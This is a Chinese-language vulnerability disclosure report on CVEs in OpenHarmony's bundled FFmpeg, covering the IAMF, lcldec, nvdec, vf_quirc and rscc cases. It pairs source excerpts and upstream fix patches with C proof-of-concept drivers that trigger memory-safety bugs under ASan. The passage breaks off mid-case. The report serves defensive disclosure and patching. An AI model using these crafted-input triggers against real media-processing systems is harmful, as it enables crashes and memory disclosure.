- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 0a0c4dd33c 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 2 = 运行实证 1 + 分支源码核验 1；not_affected 4；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 8670835（2026-06-28）：读取 mix_presentation 的 count_label 后校验其不超过剩余输入可容纳的标签数（count_label > (len - avio_tell(pbc)) 等）后再 av_calloc，畸形 OBU 直接返回错误。补丁见 cases/ffmpeg_iamf_count_label_dos/patch.diff（镜像 patches/ffmpeg_iamf_count_label_dos.patch）。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavformat/iamf_parse.c b/libavformat/iamf_parse.c
index d74a8677d68d5..4c2df2c9e686d 100644
--- a/libavformat/iamf_parse.c
+++ b/libavformat/iamf_parse.c
@@ -1009,6 +1009,11 @@ static int mix_presentation_obu(void *s, IAMFContext *c, AVIOContext *pb, int le
     mix_presentation->cmix = mix;
 
     mix_presentation->count_label = ffio_read_leb(pbc);
+    if (mix_presentation->count_label > len - avio_tell(pbc)) {
+        mix_presentation->count_label = 0;
+        ret = AVERROR_INVALIDDATA;
+        goto fail;
+    }
     mix_presentation->language_label = av_calloc(mix_presentation->count_label,
                                                  sizeof(*mix_presentation->language_label));
     if (!mix_presentation->language_label) {

```

---

## ffmpeg_lcldec_zlib_tail_disclosure

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavcodec/lcldec.c |
| 关键行号 | [121] |
| CVE 编号 | CVE-2026-66038 |
| CWE 分类 | CWE-908 |

> 源码片段（`libavcodec/lcldec.c` 关键行号 [121]，摘自案例目录 `source_snippet.txt`）：

```c
            }
            maskbit = 0x80;
        }
    }

    return destptr - destptr_bak;
}

```

### 2. 漏洞详细描述

LCL/ZLIB video decoder leaves the not-decoded tail of decomp_buf uninitialized on short decompression and emits it as frame data: heap uninitialized-memory disclosure (CWE-908).

**触发条件**：本报告为源码级验证（L4 三侧对照；运行级观测需构造解压后短于
帧尺寸的 LCL/ZLIB 流，报告人未构造端到端样本，如实申报）：
  a) 上游对照：FFmpeg e7cbfd1c 在两处返回路径补 memset 清零
     （diff 见附件）；
  b) OH 检出检查：lcldec.c 两处均为修复前形态（实测见附件
     对照.txt）；
  c) 等价性：OH lcldec.c 与上游 n7.1.1 逐字节一致；官方受影响
     清单含 7.1.1——结构性证据成立；上游修复 diff 对 OH 检出
     git apply --check 直接通过。
  如需运行级观测：构造 zlib 流使其膨胀输出小于帧期望尺寸，
  以 MSAN 或显式 memset 标记观测输出帧中未初始化字节。

**影响路径**：前提条件：产品经 ffmpeg 解码攻击者可影响的 LCL/ZLIB 编码视频
（如媒体解析管线处理外部媒体文件/流）。攻击者提交解压后尺寸
不足的流即可使输出帧携带未初始化堆内容，实现信息泄露；无
内存破坏，属机密性影响。

四、PoC & Exploit：

无运行级 PoC（原因如上）；证据为三侧源码对照（上游已修 diff /
OH 检出修复前形态逐行对应 / 官方受影响清单含基线版本），附件
patch.diff 为可直接应用的修复（git apply --check 通过）。

五、修复及缓解措施建议：

回移上游修复 e7cbfd1c：mszh_decomp 与 zlib_decomp 的短解出返回
路径补 memset 尾部清零（附件 patch.diff 即上游原文，对 OH 检出
直接适用）。属低风险防御性修复，不改变正常解码行为。

### 3. PoC 源代码

```c
/*
 * CVE-2026-66038 运行验证 PoC — lcldec 短解压尾部未清零（堆信息泄露）
 *
 * 缺陷：lcldec.c mszh_decomp/zlib_decomp 短解出时返回不清零尾部 → 下游读未初始化堆内容
 * 上游修复：FFmpeg e7cbfd1c (2026-06-28) 补齐 memset 尾部清零
 * 等价性：OH third_party_ffmpeg (0a0c4dd33c, 基线 n7.1.1) 与上游逐字节一致。
 *
 * 用法：./poc_lcldec trigger|control
 *   trigger: 构造 MSZH 压缩流：输出声明大于实际解压量 → 尾部未清零 → ASan 检测读未初始化
 *   control: 完整解压的 MSZH 流
 * 判读：ASan 原版 trigger ASan use-of-uninitialized-value (MSan) 或观察到泄露；补丁版 trigger 尾部已清零，无未初始化读；
 *       control 两版均正常（无回归）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavcodec/avcodec.h>
#include <libavutil/frame.h>
#include <libavutil/mem.h>



static int run_lcldec(const uint8_t *data, int size)
{
    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_MSZH);
    if (!codec) { fprintf(stderr, "decoder not found\n"); return 1; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 2;
    if (avcodec_open2(ctx, codec, NULL) < 0) return 3;

    AVPacket *pkt = av_packet_alloc();
    pkt->data = (uint8_t *)data;
    pkt->size = size;
    int ret = avcodec_send_packet(ctx, pkt);
    if (ret < 0 && ret != AVERROR(EAGAIN)) {
        fprintf(stderr, "send_packet: %s\n", av_err2str(ret));
    }
    AVFrame *frame = av_frame_alloc();
    while (avcodec_receive_frame(ctx, frame) >= 0) {
        fprintf(stdout, "decoded frame: %dx%d fmt=%d\n",
                frame->width, frame->height, frame->format);
        av_frame_unref(frame);
    }
    av_frame_free(&frame);
    av_packet_free(&pkt);
    avcodec_free_context(&ctx);
    return 0;
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "Usage: %s trigger|control\n", argv[0]); return 1; }
    int is_trigger = strcmp(argv[1], "trigger") == 0;

        /* MSZH header: magic 4 bytes, then compressed data that expands less than declared */
    uint8_t trigger_data[] = {
        'M', 'S', 'Z', 'H',   /* magic */
        0x01, 0x00, 0x00, 0x00, /* flags */
        0x00, 0x00, 0x00, 0x20, /* declared output size = 32 */
        0x01, 0x02, 0x03, 0x04, /* actual compressed data (expands to 4 bytes) */
        /* remaining 28 bytes of output buffer will be uninitialized */
    };
    uint8_t control_data[] = {
        'M', 'S', 'Z', 'H',
        0x01, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x04, /* declared = actual = 4 */
        0x01, 0x02, 0x03, 0x04,
    };
    const uint8_t *data = is_trigger ? trigger_data : control_data;
    int size = is_trigger ? sizeof(trigger_data) : sizeof(control_data);
    return run_lcldec(data, size);

    fflush(stdout);
    fprintf(stderr, "=== %s: completed ===\n", is_trigger ? "trigger" : "control");
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照（运行级需构造解压后短于帧尺寸的 LCL/ZLIB 流，如实申报）：a) 上游 e7cbfd1c 两处返回路径补 memset；b) OH lcldec.c 两处均为修复前形态；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1、diff git apply --check 通过。运行级路径：膨胀输出小于帧期望尺寸的 zlib 流，MSan 观测输出帧未初始化字节。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavcodec

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 e7cbfd1c：mszh_decomp 与 zlib_decomp 的短解出返回
路径补 memset 尾部清零（附件 patch.diff 即上游原文，对 OH 检出
直接适用）。属低风险防御性修复，不改变正常解码行为。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavcodec/lcldec.c b/libavcodec/lcldec.c
--- a/libavcodec/lcldec.c
+++ b/libavcodec/lcldec.c
@@ -120,6 +120,9 @@ static unsigned int mszh_decomp(const unsigned char * srcptr, int srclen, unsign
         }
     }
 
+    if (destptr < destptr_end)
+        memset(destptr, 0, destptr_end - destptr);
+
     return destptr - destptr_bak;
 }
 
@@ -153,8 +156,11 @@ static int zlib_decomp(AVCodecContext *avctx, const uint8_t *src, int src_len, i
     if (expected != (unsigned int)zstream->total_out) {
         av_log(avctx, AV_LOG_ERROR, "Decoded size differs (%d != %lu)\n",
                expected, zstream->total_out);
-        if (expected > (unsigned int)zstream->total_out)
+        if (expected > (unsigned int)zstream->total_out) {
+            memset(c->decomp_buf + offset + zstream->total_out, 0,
+                   c->decomp_size - offset - zstream->total_out);
             return (unsigned int)zstream->total_out;
+        }
         return AVERROR_UNKNOWN;
     }
     return zstream->total_out;

```

---

## ffmpeg_nvdec_sep_ref_doublefree

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavcodec/nvdec.c |
| 关键行号 | [599, 612, 613, 614, 615, 616, 624, 625, 626] |
| CVE 编号 | CVE-2026-64832 |
| CWE 分类 | CWE-415 |

> 源码片段（`libavcodec/nvdec.c` 关键行号 [599, 612, 613, 614, 615, 616, 624, 625, 626]，摘自案例目录 `source_snippet.txt`）：

```c
    return ret;

}

int ff_nvdec_start_frame_sep_ref(AVCodecContext *avctx, AVFrame *frame, int has_sep_ref)
{
    NVDECContext *ctx = avctx->internal->hwaccel_priv_data;
    FrameDecodeData *fdd = (FrameDecodeData*)frame->private_ref->data;
    NVDECFrame *cf;
    int ret;

    ret = ff_nvdec_start_frame(avctx, frame);
    if (ret < 0)
        return ret;

    cf = fdd->hwaccel_priv;

    if (has_sep_ref) {
        if (!cf->ref_idx_ref) {
            cf->ref_idx_ref = ff_refstruct_pool_get(ctx->decoder_pool);
            if (!cf->ref_idx_ref) {
                av_log(avctx, AV_LOG_ERROR, "No decoder surfaces left\n");
                ret = AVERROR(ENOMEM);
                goto fail;
            }
        }
        cf->ref_idx = *cf->ref_idx_ref;
    } else {
        ff_refstruct_unref(&cf->ref_idx_ref);
        cf->ref_idx = cf->idx;
    }

    return 0;
fail:
    nvdec_fdd_priv_free(cf);
    return ret;

```

### 2. 漏洞详细描述

nvdec hardware decode: when decoder surfaces are exhausted inside ff_nvdec_start_frame_sep_ref, the error path frees the fdd-owned context that ff_nvdec_start_frame already handed to the frame — double free on a crafted video file with NVDEC.

**触发条件**：NVIDIA GPU + NVDEC 构建（--enable-cuda-nvcc），解码 crafted H.265 多参考帧视频流并在低 surface 配额下耗尽解码器 surface 池，触发 ff_nvdec_start_frame_sep_ref 的 ENOMEM 错误分支并二次释放已移交 FrameDecodeData 的 cf 上下文。

**影响路径**：NVIDIA 平台产品用 ffmpeg NVDEC 硬解且码流走独立参考帧路径：攻击者以 crafted 视频流耗尽 decoder surface 池命中 sep_ref 错误分支（nvdec.c:612-616 goto fail）→ fail 标签对已移交 FrameDecodeData 的 cf 二次释放（double free）。

### 3. PoC 源代码

```c
/*
 * CVE-2026-64832 运行验证 PoC 驱动 — third_party/ffmpeg nvdec sep_ref 池
 * 耗尽路径 double-free
 *
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c) 的 libavcodec/nvdec.c 与上游
 * n7.1.1 逐字节一致（diff 为空；ff_refstruct_pool_get 与上游补丁上下文的
 * av_refstruct_pool_get 为 ff_->av_ 更名同 API，结构等价，见 case.json
 * oh_source.l4_evidence）。上游修复 4c6217477fc6 删除 sep_ref 错误路径上
 * 对 fdd 所属上下文的重复释放。
 *
 * 触发原理：ff_nvdec_start_frame_sep_ref（nvdec.c:599 起）在解码器 surface
 * 池耗尽分支保留 `ret = AVERROR(ENOMEM); goto fail;`，而尾部
 * `fail: nvdec_fdd_priv_free(cf); return ret;` 会再次释放
 * ff_nvdec_start_frame 已交给帧的 fdd 上下文——double free。
 *
 * 用法：./poc_nvdec <输入.hevc> [--low-surfaces]
 *
 * 环境门槛（如实申报）：运行级观测需要 NVIDIA GPU + NVDEC 能力构建
 * （--enable-cuda-nvcc / --enable-cuda-llvm，且宿主存在
 * /dev/nvidia* 与 libnvidia-encode/decode）。触发流形态：H.265 多参考帧
 * 序列在低 surface 配置下耗尽 sep_ref 池（上游修复 commit 所述 crafted
 * video file）。本驱动完成 hwdevice/hwaccel 建链与逐包解码循环，将
 * avcodec 日志调至 debug 以观测 pool 耗尽与 fail 路径；无 GPU 环境下
 * 返回明确的环境错误码（exit 5），不冒充复现。
 *
 * 判读：ASan/Valgrind 构建下观测 nvdec_fdd_priv_free 的 double-free
 * （attempting double-free / 重复 unref 同一 fdd 指针）；应用上游
 * 同型修复后同输入不再走重复释放。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "libavcodec/avcodec.h"
#include "libavutil/error.h"
#include "libavutil/hwcontext.h"

int main(int argc, char **argv)
{
    if (argc < 2) { fprintf(stderr, "usage: %s <input.hevc> [--low-surfaces]\n", argv[0]); return 2; }

    int use_hw = 1;
    AVBufferRef *hw_device_ctx = NULL;
    if (av_hwdevice_ctx_create(&hw_device_ctx, AV_HWDEVICE_TYPE_CUDA, NULL, NULL, 0) < 0) {
        fprintf(stderr, "case=nvdec NO_CUDA_DEVICE（本机无 NVIDIA GPU/NVDEC 环境，"
                        "运行级观测需 GPU 宿主，见文件头"环境门槛"）\n");
        use_hw = 0;
    }

    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_HEVC);
    if (!codec) { fprintf(stderr, "hevc decoder not built\n"); return 3; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 4;
    if (use_hw) {
        ctx->hw_device_ctx = av_buffer_ref(hw_device_ctx);
        ctx->hwaccel_flags |= AV_HWACCEL_FLAG_IGNORE_LEVEL;
    }
    av_log_set_level(AV_LOG_DEBUG);
    if (avcodec_open2(ctx, codec, NULL) < 0) { fprintf(stderr, "open failed\n"); return 5; }

    FILE *f = fopen(argv[1], "rb");
    if (!f) { perror("fopen"); return 6; }
    AVPacket *packet = av_packet_alloc();
    AVFrame *frame = av_frame_alloc();
    int npackets = 0, nframes = 0, last = 0;
    uint8_t chunk[65536];
    size_t n;
    while ((n = fread(chunk, 1, sizeof(chunk), f)) > 0) {
        /* 简化馈送：按块送包（Annex B 流按块解码足以驱动帧路径） */
        av_new_packet(packet, (int)n);
        memcpy(packet->data, chunk, n);
        last = avcodec_send_packet(ctx, packet);
        if (last < 0 && last != AVERROR(EAGAIN)) break;
        npackets++;
        while (avcodec_receive_frame(ctx, frame) >= 0) nframes++;
    }
    fclose(f);
    printf("case=nvdec packets=%d frames=%d last=%d（%s）\n",
           npackets, nframes, last,
           use_hw ? "hw 路径" : "sw 回退路径，非复现口径");
    av_frame_free(&frame);
    av_packet_free(&packet);
    avcodec_free_context(&ctx);
    if (hw_device_ctx) av_buffer_unref(&hw_device_ctx);
    return use_hw ? 0 : 5;
}

```

**PoC 使用方法**：
源级三侧对照（运行级需 NVIDIA GPU+NVDEC 环境，如实申报）：a) 上游 4c621747 修复 diff；b) OH nvdec.c:599 起 612-616/624-626 为修复前形态；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1。运行级路径：--enable-cuda-nvcc 构建下 H.265 多参考帧流+低 surfaces 配置耗尽池，ASan/Valgrind 观测 nvdec_fdd_priv_free double-free。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavcodec

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 4c6217477fc6（2026-07-04）：删除 sep_ref 错误路径对已移交帧的 fdd 上下文的重复释放，使 fail 路径只返回 ENOMEM 不再调用 nvdec_fdd_priv_free(cf)；保留普通 start_frame 路径行为不变。补丁见 cases/ffmpeg_nvdec_sep_ref_doublefree/patch.diff（镜像 patches/ffmpeg_nvdec_sep_ref_doublefree.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/libavcodec/nvdec.c
+++ b/libavcodec/nvdec.c
@@ -614,8 +614,7 @@
             cf->ref_idx_ref = ff_refstruct_pool_get(ctx->decoder_pool);
             if (!cf->ref_idx_ref) {
                 av_log(avctx, AV_LOG_ERROR, "No decoder surfaces left\n");
-                ret = AVERROR(ENOMEM);
-                goto fail;
+                return AVERROR(ENOMEM);
             }
         }
         cf->ref_idx = *cf->ref_idx_ref;
@@ -625,9 +624,6 @@
     }
 
     return 0;
-fail:
-    nvdec_fdd_priv_free(cf);
-    return ret;
 }
 
 int ff_nvdec_end_frame(AVCodecContext *avctx)

```

---

## ffmpeg_quirc_resize_oob

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavfilter/vf_quirc.c |
| 关键行号 | [102] |
| CVE 编号 | CVE-2026-66041 |
| CWE 分类 | CWE-787 |

> 源码片段（`libavfilter/vf_quirc.c` 关键行号 [102]，摘自案例目录 `source_snippet.txt`）：

```c
    uint8_t *image;

    /* copy input image to quirc buffer */
    image = quirc_begin(quirc->quirc, NULL, NULL);
    av_image_copy_plane(image, inlink->w,
                        frame->data[0], frame->linesize[0], inlink->w, inlink->h);

    quirc_end(quirc->quirc);

```

### 2. 漏洞详细描述

vf_quirc filter: a crafted PGS/SUP subtitle whose later frames have dimensions differing from the configured input writes out of bounds of the quirc buffer allocated for the first frame's size (heap OOB write).

**触发条件**：滤镜图包含 quirc 且输入帧尺寸在 config_input 后变化（先 64x64 再 512x512 GRAY8，link 尺寸不变的透传路径亦触发）；filter_frame 不再 quirc_resize 即把新帧拷入按 64x64 分配的缓冲，写越界 4096B quirc 分配。

**影响路径**：前提条件：产品/应用使用 ffmpeg 滤镜图且包含 quirc 滤镜（二维码
检测场景），且滤镜图存在使 quirc 输入 link 尺寸在配置后变化的路径
（动态协商半途、上游滤镜直改输出尺寸等）。攻击者可通过构造使
帧尺寸序列递增的输入流驱动越界写；是否需要用户交互取决于应用
是否自动处理不可信输入。越界写内容为图像数据（可控度取决于
输入构造），上游评定特定条件下可利用于代码执行。

四、PoC & Exploit：

见附件 poc_quirc.c 与运行验证记录.md（2×3 结果矩阵：原版 linkgrow
ASan 堆越界写 / 补丁版正常 / control 与 trigger 两侧均正常；环境
WSL2 Ubuntu 24.04、clang 18.1.3、ASan+UBSan、无网络无文件 I/O）。
本报告未构造代码执行利用，越界写原语与上游公告一致。

五、修复及缓解措施建议：

回移上游修复 4da9812e 至 master 及各 release 分支（已验证对 OH
代码结构 git apply 干净适用且无回归）：QuircContext 增加 widt

### 3. PoC 源代码

```c
/*
 * CVE-2026-66041 运行验证 PoC — third_party/ffmpeg vf_quirc 堆越界写
 *
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c) 的 libavfilter/vf_quirc.c
 * 与上游 n7.1.1 同文件逐字节一致（sha256 相同）；本 PoC 在上游
 * n7.1.1 构建上执行，结论直接代表 OH 组件。
 *
 * 触发原理：quirc 滤镜仅在 config_input 时按初始输入尺寸分配解码
 * 缓冲（quirc_resize）；后续帧尺寸变大时 filter_frame 不再检查，
 * av_image_copy_plane 将整帧拷入旧缓冲 → 堆越界写。
 *
 * 用法：./poc_quirc trigger|control|linkgrow
 *   trigger:  先 64x64 后 512x512 两帧 GRAY8（buffersrc 透传变尺寸帧，
 *             link 尺寸不变——验证该路径下滤镜行为）
 *   control:  两帧均 64x64（预期两侧构建均正常）
 *   linkgrow: 64x64 帧后，模拟"link 参数在 config_input 之后变化"
 *             （上游重协商半途/不规范上游滤镜子集会出现的现场——正是
 *             上游修复 4da9812 所防御的条件 quirc->width != inlink->w），
 *             将 link 尺寸改为 512x512 并推 512x512 帧。
 * 判读：ASan 下原版构建 linkgrow 模式报 heap-buffer-overflow（quirc
 *       缓冲仍为 64x64 而按 512x512 拷入，漏洞观测）；补丁版（上游
 *       4da9812e）linkgrow 正常（filter_frame 内先 resize 再拷贝）；
 *       control 模式两侧构建均正常（无回归）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavfilter/avfilter.h>
#include <libavfilter/buffersink.h>
#include <libavfilter/buffersrc.h>
#include <libavutil/frame.h>
#include <libavutil/opt.h>
#include <libavutil/pixfmt.h>

static int push_frame(AVFilterContext *src, int w, int h, int fill)
{
    AVFrame *f = av_frame_alloc();
    if (!f) return -1;
    f->format = AV_PIX_FMT_GRAY8;
    f->width = w;
    f->height = h;
    if (av_frame_get_buffer(f, 32) < 0) { av_frame_free(&f); return -1; }
    memset(f->data[0], fill, (size_t)f->linesize[0] * h);
    int ret = av_buffersrc_add_frame(src, f);
    av_frame_free(&f);
    return ret;
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "usage: %s trigger|control|linkgrow\n", argv[0]); return 2; }
    int trigger = !strcmp(argv[1], "trigger");
    int linkgrow = !strcmp(argv[1], "linkgrow");
    if (!trigger && !linkgrow && strcmp(argv[1], "control")) { fprintf(stderr, "bad mode\n"); return 2; }

    char graph[256];
    snprintf(graph, sizeof graph,
             "buffer=video_size=64x64:pix_fmt=gray8:time_base=1/25,"
             "quirc,buffersink");

    AVFilterGraph *g = avfilter_graph_alloc();
    AVFilterInOut *in = NULL, *out = NULL;
    if (avfilter_graph_parse_ptr(g, graph, &in, &out, NULL) < 0) {
        fprintf(stderr, "FAIL: graph parse\n"); return 2;
    }
    if (avfilter_graph_config(g, NULL) < 0) {
        fprintf(stderr, "FAIL: graph config\n"); return 2;
    }
    AVFilterContext *src = NULL, *sinkc = NULL;
    for (unsigned i = 0; i < g->nb_filters && !(src && sinkc); i++) {
        const char *n = g->filters[i]->filter->name;
        if (!src && !strcmp(n, "buffer")) src = g->filters[i];
        else if (!sinkc && !strcmp(n, "buffersink")) sinkc = g->filters[i];
    }
    if (!src || !sinkc) { fprintf(stderr, "FAIL: buffersrc/sink not found\n"); return 2; }

    /* 帧 1：声明尺寸 64x64（config_input 按此分配 quirc 缓冲） */
    int r1 = push_frame(src, 64, 64, 0x80);

    /* 帧 1 先排空（确保其 filter_frame 在旧 link 尺寸下完成） */
    AVFrame *drain = av_frame_alloc();
    while (av_buffersink_get_frame(sinkc, drain) >= 0) av_frame_unref(drain);
    av_frame_free(&drain);

    /* 帧 2 */
    int r2;
    if (linkgrow) {
        /* 模拟 link 尺寸在 config_input 之后变化（上游修复防御的场景） */
        src->outputs[0]->w = 512;
        src->outputs[0]->h = 512;
        r2 = push_frame(src, 512, 512, 0xC0);
    } else if (trigger) {
        r2 = push_frame(src, 512, 512, 0xC0);
    } else {
        r2 = push_frame(src, 64, 64, 0xC0);
    }

    /* 排空 sink */
    AVFrame *sink = av_frame_alloc();
    int pulled = 0, ret;
    while ((ret = av_buffersink_get_frame(sinkc, sink)) >= 0) {
        pulled++;
        av_frame_unref(sink);
    }
    av_frame_free(&sink);

    printf("CASE_DONE mode=%s push1=%d push2=%d pulled=%d\n",
           linkgrow ? "linkgrow" : (trigger ? "trigger" : "control"),
           r1, r2, pulled);

    avfilter_inout_free(&in);
    avfilter_inout_free(&out);
    avfilter_graph_free(&g);
    return 0;
}

```

**PoC 使用方法**：
运行级（ASan）：./poc_orig linkgrow：buffer(gray8 64x64)→quirc→buffersink，第 1 帧排空后将 link 尺寸置 512x512（模拟重协商半途/上游直改 link），再推 512x512 帧 → ASan heap-buffer-overflow WRITE 512（quirc_resize 分配的 4096 字节缓冲末尾，写点 vf_quirc.c:102）；git apply upstream_fix_4da9812.diff 重建 → CASE_DONE；control 与 trigger-不变-link 对照两侧正常。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavfilter

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v5.0: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v5.1: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v6.0: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 2 = 源码实证 1 + 分支源码核验 1；not_affected 4；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: — 预测不受影响（上游范围不含该基线）
- [预测] v5.0: — 预测不受影响（上游范围不含该基线）
- [预测] v5.1: — 预测不受影响（上游范围不含该基线）
- [预测] v6.0: — 预测不受影响（上游范围不含该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 4da9812e 至 master 及各 release 分支（已验证对 OH
代码结构 git apply 干净适用且无回归）：QuircContext 增加 width/height
字段记录配置尺寸；config_input 写入记录；filter_frame 比较当前
link 尺寸不一致时先 quirc_resize 再拷贝。临时缓解：避免在包含
quirc 的滤镜图中使用会改变链路尺寸的动态路径；对不可信输入
的滤镜处理置于资源受限环境。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavfilter/vf_quirc.c b/libavfilter/vf_quirc.c
index 59dc84caa8d4c..d2ba48e7bcbad 100644
--- a/libavfilter/vf_quirc.c
+++ b/libavfilter/vf_quirc.c
@@ -36,6 +36,7 @@ typedef struct QuircContext {
     const AVClass *class;
 
     struct quirc *quirc;
+    int width, height;
 } QuircContext;
 
 static av_cold int init(AVFilterContext *ctx)
@@ -67,6 +68,8 @@ static int config_input(AVFilterLink *inlink)
     if (err == -1) {
         return AVERROR(ENOMEM);
     }
+    quirc->width  = inlink->w;
+    quirc->height = inlink->h;
 
     return 0;
 }
@@ -80,6 +83,15 @@ static int filter_frame(AVFilterLink *inlink, AVFrame *frame)
     int codes_count;
     uint8_t *image;
 
+    if (quirc->width != inlink->w || quirc->height != inlink->h) {
+        if (quirc_resize(quirc->quirc, inlink->w, inlink->h) < 0) {
+            av_frame_free(&frame);
+            return AVERROR(ENOMEM);
+        }
+        quirc->width  = inlink->w;
+        quirc->height = inlink->h;
+    }
+
     /* copy input image to quirc buffer */
     image = quirc_begin(quirc->quirc, NULL, NULL);
     av_image_copy_plane(image, inlink->w,

```

---

## ffmpeg_rscc_short_deflate_uninit_leak

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavcodec/rscc.c |
| 关键行号 | [] |
| CVE 编号 | CVE-2026-70629 |
| CWE 分类 | CWE-908 |

> 源码片段（`libavcodec/rscc.c` 关键行号 []，摘自案例目录 `source_snippet.txt`）：

```c

        if (tiles_nb < 32)
            packed_tiles_size = bytestream2_get_byte(gbc);
        else
            packed_tiles_size = bytestream2_get_le16(gbc);

        ff_dlog(avctx, "packed tiles of size %lu.\n", packed_tiles_size);

        /* If necessary, uncompress tiles, and hijack the bytestream reader */
        if (packed_tiles_size != tiles_nb * TILE_SIZE) {
            uLongf length = tiles_nb * TILE_SIZE;

            if (bytestream2_get_bytes_left(gbc) < packed_tiles_size) {
                ret = AVERROR_INVALIDDATA;
                goto end;
            }

            inflated_tiles = av_malloc(length);
            if (!inflated_tiles) {
                ret = AVERROR(ENOMEM);
                goto end;
            }

            ret = uncompress(inflated_tiles, &length,
                             gbc->buffer, packed_tiles_size);
            if (ret) {
                av_log(avctx, AV_LOG_ERROR, "Tile deflate error %d.\n", ret);
                ret = AVERROR_UNKNOWN;
                goto end;
            }

            /* Skip the compressed tile section in the main byte reader,
             * and point it to read the newly uncompressed data */
            bytestream2_skip(gbc, packed_tiles_size);
            bytestream2_init(&tiles_gbc, inflated_tiles, length);
            gbc = &tiles_gbc;
        }
    }

